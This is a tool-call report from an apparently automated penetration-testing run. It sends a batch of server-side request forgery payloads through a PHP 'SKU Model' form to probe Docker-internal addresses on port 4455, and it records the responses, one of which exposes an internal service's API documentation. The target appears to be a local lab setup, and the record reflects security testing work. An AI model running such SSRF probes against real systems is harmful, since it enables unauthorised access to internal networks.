# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-5
- **Identifier**: ssrf_port_bypass_docker_ips
- **Call ID**: 3JWcIKqAAFGqjLSWADaofFrRvkj

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 6
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
packet: |-
    POST /sku_url.php HTTP/1.1
    Host: 127.0.0.1:8081
    User-Agent: Mozilla/5.0
    Content-Type: application/x-www-form-urlencoded
    Accept: */*

    url={{PATH}}
paths: |-
    http%3A%2F%2F172.18.0.1%3A4455%2F
    http%3A%2F%2F172.18.0.2%3A4455%2F
    http%3A%2F%2F172.18.0.3%3A4455%2F
    http%3A%2F%2F172.18.0.4%3A4455%2F
    http%3A%2F%2Fhost.docker.internal%3A4455%2F
    http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%26data%3Dtest
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/6] http%3A%2F%2F172.18.0.1%3A4455%2F -> Status: 200, Size: 746 bytes
[info] [6/6] http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%26data%3Dtest -> Status: 200, Size: 820 bytes
[info] [3/6] http%3A%2F%2F172.18.0.3%3A4455%2F -> Status: 200, Size: 746 bytes
[info] [2/6] http%3A%2F%2F172.18.0.2%3A4455%2F -> Status: 200, Size: 1140 bytes
[info] [5/6] http%3A%2F%2Fhost.docker.internal%3A4455%2F -> Status: 200, Size: 996 bytes
[info] [4/6] http%3A%2F%2F172.18.0.4%3A4455%2F -> Status: 200, Size: 744 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2875786907.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #1 ---
Path: http%3A%2F%2F172.18.0.1%3A4455%2F
Status: 200
Size: 746 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:09:43 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 746

<br />
<b>Warning</b>:  file_get_contents(http://172.18.0.1:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://172.18.0.1:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #6 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%26data%3Dtest
Status: 200
Size: 820 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:09:43 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 820

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/sku_process&amp;data=test): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_process&amp;data=test" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #3 ---
Path: http%3A%2F%2F172.18.0.3%3A4455%2F
Status: 200
Size: 746 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:09:43 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 746

<br />
<b>Warning</b>:  file_get_contents(http://172.18.0.3:4455/): Failed to open stream: Connection refused in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://172.18.0.3:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #2 ---
Path: http%3A%2F%2F172.18.0.2%3A4455%2F
Status: 200
Size: 1140 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:09:43 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1140

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://172.18.0.2:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            SKU Model Service is running on port 4455. <br/><br/>Sku Service Remote Function - BETA Documentation.<br/><br/><strong>Transfer</strong> - Allow you to view transfer between SKU<br/><ul><li>http://127.0.0.1:4455/sku_transfer</li></ul><strong>Validate</strong> - Allow you to validate a SKU number<br/><ul><li>http://127.0.0.1:4455/sku_validation</li></ul><strong>Process</strong> - Allow you to upload and process an SKU number with a valid blob data<br/><li>Method: POST</li><li>Parameters:  data JPG file of the SKU number. </li><ul><li>http://127.0.0.1:4455/sku_process</li></ul>
        </div>
    

</body>
</html>


--- Request #5 ---
Path: http%3A%2F%2Fhost.docker.internal%3A4455%2F
Status: 200
Size: 996 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:09:43 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 996

<br />
<b>Warning</b>:  file_get_contents(): php_network_getaddresses: getaddrinfo failed: Name or service not known in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<br />
<b>Warning</b>:  file_get_contents(http://host.docker.internal:4455/): Failed to open stream: php_network_getaddresses: getaddrinfo failed: Name or service not known in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://host.docker.internal:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #4 ---
Path: http%3A%2F%2F172.18.0.4%3A4455%2F
Status: 200
Size: 744 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:09:43 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 744

<br />
<b>Warning</b>:  file_get_contents(http://172.18.0.4:4455/): Failed to open stream: No route to host in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://172.18.0.4:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      http%3A%2F%2F172.18.0.1%3A4455%2F                  200      746       
[info] 6      http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%2...   200      820       
[info] 3      http%3A%2F%2F172.18.0.3%3A4455%2F                  200      746       
[info] 2      http%3A%2F%2F172.18.0.2%3A4455%2F                  200      1140      
[info] 5      http%3A%2F%2Fhost.docker.internal%3A4455%2F        200      996       
[info] 4      http%3A%2F%2F172.18.0.4%3A4455%2F                  200      744       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
